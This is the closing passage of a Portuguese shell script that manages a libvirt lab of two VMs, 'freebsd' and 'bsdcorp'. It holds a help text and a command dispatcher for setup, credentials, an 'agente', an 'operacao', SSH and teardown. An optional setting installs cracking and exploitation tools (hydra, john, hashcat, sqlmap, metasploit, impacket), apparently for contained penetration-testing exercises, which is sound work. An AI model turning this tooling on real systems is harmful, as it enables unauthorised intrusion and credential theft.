  ssh <vm> [cmd]     abre SSH em freebsd ou bsdcorp
  parar | iniciar    desliga / liga as VMs
  destruir [--tudo] [-y]
                     apaga VMs, discos e rede (--tudo: também imagens-base, cache e .lab/)

Variáveis úteis: LAB_SUBNET (padrão 192.168.77), LAB_FREEBSD_RAM / LAB_BSDCORP_RAM (MiB),
LAB_FREEBSD_DISK / LAB_BSDCORP_DISK (GiB), LAB_POOL (pool do libvirt), LAB_ARSENAL=completo
(instala hydra, john, hashcat, sqlmap, metasploit, impacket e trivy no FreeBSD).
EOF
}

case "${1:-ajuda}" in
    subir|up)             shift; cmd_subir "$@" ;;
    status)               shift; cmd_status ;;
    credenciais|creds)    shift; cmd_credenciais ;;
    agente|agent)         shift; cmd_agente ;;
    operacao|operation)   shift; cmd_operacao ;;
    ssh)                  shift; cmd_ssh "$@" ;;
    parar|down|stop)      shift; cmd_parar ;;
    iniciar|start)        shift; cmd_iniciar ;;
    destruir|destroy)     shift; cmd_destruir "$@" ;;
    ajuda|help|-h|--help) cmd_ajuda ;;
    *) cmd_ajuda; exit 1 ;;
esac
